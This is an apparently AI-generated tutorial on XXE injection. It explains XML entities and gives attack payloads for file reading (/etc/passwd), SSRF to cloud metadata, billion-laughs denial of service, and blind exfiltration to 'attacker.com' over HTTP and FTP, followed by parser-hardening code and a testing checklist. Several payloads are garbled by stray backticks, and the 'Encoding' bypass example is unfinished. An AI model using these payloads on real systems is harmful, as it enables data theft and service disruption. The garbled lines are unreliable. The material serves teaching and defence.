### What is XXE Injection?

XML External Entity (XXE) injection is a web security vulnerability that occurs when an application processes XML input containing external entity references in an insecure manner. This vulnerability allows attackers to:

- Read arbitrary files from the server
    
- Perform Server-Side Request Forgery (SSRF) attacks
    
- Conduct port scanning of internal systems
    
- Execute denial-of-service attacks
    
- In some cases, achieve remote code execution
    

### XML Basics Explained

XML Document Structure:

text

<?xml version="1.0" encoding="UTF-8"?>
<!-- XML Declaration -->
<user>                    <!-- Root Element -->
    <name>John Doe</name> <!-- Child Element -->
    <email>john@example.com</email>
</user>

XML Entities - The Core of XXE:

Entities are like variables in XML. They can be defined and referenced within the document.

text

<!-- Internal Entity Definition -->
<!ENTITY company "Acme Corporation">

<!-- External Entity Definition -->
<!ENTITY external SYSTEM "http://example.com/file">

<!-- Parameter Entity (used in DTD) -->
<!ENTITY % param "value">

Document Type Definition (DTD):

DTD defines the structure and legal elements of an XML document. This is where entities are typically defined.

text

<!DOCTYPE root-element [
    <!-- Entity Definitions Go Here -->
    <!ENTITY test "Hello World">
]>

### How XML Parsing Works

When an XML parser processes a document:

1. It reads the XML declaration
    
2. Processes the DTD (if present)
    
3. Resolves entity references
    
4. Validates the document structure
    
5. Makes the content available to the application
    

The vulnerability occurs at step 3 when external entities are resolved and their content is included in the document.

---

## Basic XXE Attacks

### Simple File Read Attack

Attack Mechanism:  
This attack reads and returns the contents of a local file on the server.

text

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [
    <!-- Define external entity pointing to a file -->
    <!ENTITY file SYSTEM "file:///etc/passwd">
]>
<data>
    <!-- Reference the entity to include file content -->
    &file;
</data>

How It Works:

1. The parser processes the DTD and loads the external entity
    
2. The file:// protocol handler reads the specified file
    
3. The entity reference &file; is replaced with the file content
    
4. The application returns the file content in its response
    

Common Target Files:

- Linux/Unix: /etc/passwd, /etc/shadow, /proc/self/environ
    
- Windows: c:\windows\win.ini, c:\boot.ini
    
- Application files: configuration files, source code, database credentials
    

### Server-Side Request Forgery (SSRF) via XXE

Attack Mechanism:  
This technique forces the server to make HTTP requests to internal or external systems.

text

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE data [
    <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<data>&ssrf;</data>

How It Works:

1. The parser processes the external entity with an HTTP URL
    
2. The server makes a request to the specified URL
    
3. The response is included in the XML document
    
4. The attacker receives information about internal systems
    

Use Cases:

- Access cloud metadata services (AWS, Azure, GCP)
    
- Scan internal network services
    
- Access internal administrative interfaces
    
- Bypass network segmentation
    

### Denial of Service Attacks

Billion Laughs Attack:  
This attack exploits entity expansion to consume excessive memory and CPU resources.

text

<?xml version="1.0"?>
<!DOCTYPE data [
    <!ENTITY a "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa">
    <!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
    <!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">
    <!ENTITY d "&c;&c;&c;&c;&c;&c;&c;&c;&c;&c;">
]>
<data>&d;</data>

Quadratic Blowup Attack:

text

<!DOCTYPE data [
    <!ENTITY a "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa">
]>
<data>&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;</data>

How It Works:

1. Entities are defined that reference other entities
    
2. When expanded, the entities create exponentially large content
    
3. The parser attempts to process this massive content
    
4. Server resources are exhausted, causing denial of service
    

---

## Advanced XXE Techniques

### Parameter Entities

Concept:  
Parameter entities are special entities that can only be used within the DTD. They are defined with a % character and referenced with %name;.

Basic Parameter Entity Example:

text

<?xml version="1.0"?>
<!DOCTYPE data [
    <!ENTITY % param "This is a parameter entity">
    <!ENTITY normal "This is a normal entity">
]>
<data>&normal;</data>

Advanced Parameter Entity Usage:

text

"<?xml version="1.0"?>
<!DOCTYPE data [
    <!ENTITY % file SYSTEM "file:///etc/passwd">
    <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?%file;'>">
    %eval;
    %exfil;
]>
test

How It Works:

1. Parameter entities allow dynamic construction of DTD content
    
2. They can be used to build other entity definitions programmatically
    
3. This enables more complex attack patterns and bypasses
    

### Nested Entity Attacks

Concept:  
Nested entities create complex reference chains that can bypass filters and enable sophisticated attacks.

Example:

text

<!DOCTYPE data [
    <!ENTITY % payload SYSTEM "file:///etc/passwd">
    <!ENTITY % outer "<!ENTITY &#x25; inner SYSTEM 'http://attacker.com/?%payload;'>">
    %outer;
    %inner;
]>

How It Works:

1. The payload entity reads the target file
    
2. The outer entity dynamically constructs another entity definition
    
3. The inner entity is created and executed
    
4. The file content is sent to the attacker's server
    

### XML Parameter Entity Injection

Concept:  
This technique exploits existing DTD files on the server system to conduct attacks.

Attack Scenario:

text

``<!DOCTYPE data [
    `<``!ENTITY % local_dtd SYSTEM `"file:///usr/share/yelp/dtd/docbookx.dtd">
    <``!ENTITY % ISOamso '
        <``!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
        <!`ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
        `&#x25;eval;
        `&#x25;error;
    '>`
    %`local_dtd;
]>`

How It Works:

1. Load a local DTD file that exists on the server
    
2. Override an entity definition within that DTD
    
3. Use the overridden entity to execute the attack
    
4. This bypasses restrictions on defining custom entities
    

### Data Exfiltration via FTP

Concept:  
Some XML parsers support FTP protocol for external entities, enabling data exfiltration.

text

``<!DOCTYPE data [
    <``!ENTITY exfil SYSTEM "ftp://attacker.com:21/passwd.txt">
]>``
``<data>&exfil;</data>``

---

## Blind XXE Exploitation

### What is Blind XXE?

Blind XXE occurs when the application processes XML externally but doesn't return the results directly in its responses. The attacker must use out-of-band techniques to extract data.

### External DTD Method

Attack Components:

malicious.dtd (hosted on attacker server):

text

`<!ENTITY % file SYSTEM "file:///etc/passwd">
`<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?file=%file;'>">
`%eval;
`%exfil;

Attack XML:

text

`<?xml version="1.0"?>
`<!DOCTYPE data [
 ``   <!ENTITY % dtd SYSTEM "http://attacker.com/malicious.dtd">
 ``   %dtd;
`]>
<data>test</data>

How It Works:

1. The XML references an external DTD from the attacker's server
    
2. The server fetches and processes the malicious DTD
    
3. The DTD defines entities that read local files
    
4. The file content is exfiltrated via HTTP request to the attacker's server
    

### Error-Based Data Exfiltration

Concept:  
Use error messages to extract data when direct output isn't available.

text

<!DOCTYPE data [
    <!ENTITY % file SYSTEM "file:///etc/passwd">
    <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
    %eval;
    %error;
]>
<data>test</data>

How It Works:

1. Attempt to load a file that includes the target file content in its path
    
2. The file doesn't exist, causing an error
    
3. The error message contains the file content
    
4. The attacker extracts data from the error response
    

### Out-of-Band via FTP

Concept:  
Use FTP protocol for data exfiltration when HTTP is blocked.

text

<!DOCTYPE data [
    <!ENTITY % file SYSTEM "file:///etc/passwd">
    <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://attacker.com/%file;'>">
    %eval;
    %exfil;
]>

---

## XXE in Different Contexts

### SOAP Services

Vulnerable SOAP Request:

text

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
<soap:Body>
<!DOCTYPE data [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<methodCall>
    <parameter>&xxe;</parameter>
</methodCall>
</soap:Body>
</soap:Envelope>

### File Upload Attacks

SVG File XXE:

text

<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg width="500px" height="500px" xmlns="http://www.w3.org/2000/svg">
    <text>&xxe;</text>
</svg>
DOCX/PPTX Files:  
These are ZIP archives containing XML files. Modify word/document.xml or [Content_Types].xml to include XXE payloads.

### JSON to XML Conversion

Vulnerable Implementation:

text

{
    "xml": "<!DOCTYPE test [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><data>&xxe;</data>"
}

If the application converts JSON to XML without proper sanitization, XXE can be triggered.

### RSS/Atom Feeds

text

<?xml version="1.0"?>
<!DOCTYPE rss [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<rss version="2.0">
    <channel>
        <title>&xxe;</title>
        <description>Latest news</description>
    </channel>
</rss>

---

## Prevention and Mitigation

### Disable DTD Processing

Java Solution:

text

DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();

// Disable DTD completely
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);

// Alternative: Enable secure processing
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);

Python Solution:

text

from defusedxml import ElementTree as ET

# defusedxml has secure defaults
tree = ET.parse(xml_file)

# Or with lxml directly
from lxml import etree
parser = etree.XMLParser(resolve_entities=False, no_network=True)
tree = etree.parse(xml_file, parser)

PHP Solution:

text

libxml_disable_entity_loader(true);

.NET Solution:

text

XmlReaderSettings settings = new XmlReaderSettings();
settings.DtdProcessing = DtdProcessing.Prohibit;
settings.XmlResolver = null;

### Input Validation and Sanitization

Whitelist Approach:

- Reject XML containing DOCTYPE declarations
    
- Remove or escape special characters
    
- Validate against XML schema
    

Input Filtering Example:

text

public String sanitizeXML(String input) {
    // Remove DOCTYPE declarations
    String sanitized = input.replaceAll("<!DOCTYPE[^>]*>", "");
    // Remove ENTITY declarations
    sanitized = sanitized.replaceAll("<!ENTITY[^>]*>", "");
    return sanitized;
}

### Use Alternative Data Formats

Whenever possible, use JSON instead of XML:

text

{
    "user": {
        "name": "John Doe",
        "email": "john@example.com"
    }
}

### Secure Parser Configuration

SAX Parser (Java):

text

SAXParserFactory spf = SAXParserFactory.newInstance();
spf.setFeature("http://xml.org/sax/features/external-general-entities", false);
spf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);

TransformerFactory (Java):

text

TransformerFactory tf = TransformerFactory.newInstance();
tf.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "");
tf.setAttribute(XMLConstants.ACCESS_EXTERNAL_STYLESHEET, "");

---

## Testing Methodology

### Manual Testing Steps

1. Identify XML Input Points
    
    - API endpoints accepting XML
        
    - File upload functionality
        
    - SOAP/REST web services
        
    - Any endpoint with Content-Type: application/xml
        
2. Test Basic Entity Processing
    
    text
    

<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe "test123">]>
<data>&xxe;</data>

Test External Entity Loading

text

<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "http://attacker.com">]>
<data>&xxe;</data>

Test File Reading

text

<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<data>&xxe;</data>

Test Blind XXE

text

<?xml version="1.0"?>
<!DOCTYPE test [
    <!ENTITY % xxe SYSTEM "http://attacker.com/test.dtd">
    %xxe;
]>
<data>test</data>

### Automated Testing Tools

- Burp Suite Professional - Built-in scanner
    
- OWASP ZAP - Active scanner
    
- XXEinjector - Specialized XXE tool
    
- Custom scripts for specific applications
    

### Testing Checklist

- Test all XML input endpoints
    
- Test file upload functionality
    
- Test SOAP/REST services
    
- Test blind XXE scenarios
    
- Test error-based exfiltration
    
- Test parameter entities
    
- Verify mitigation effectiveness
    

### Common Bypass Techniques

Case Variation:

text

<!DOCTYPE test [<!ENTITY xxe SYSTEM "FILE:///etc/passwd">]>

Encoding:

text

<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">

These notes are now in plain text format without hidden markdown, suitable for Obsidian or any text-based note-taking system. The content is comprehensive and covers all major aspects of XXE injection with detailed explanations of each technique.

This response is AI-generated, for reference only.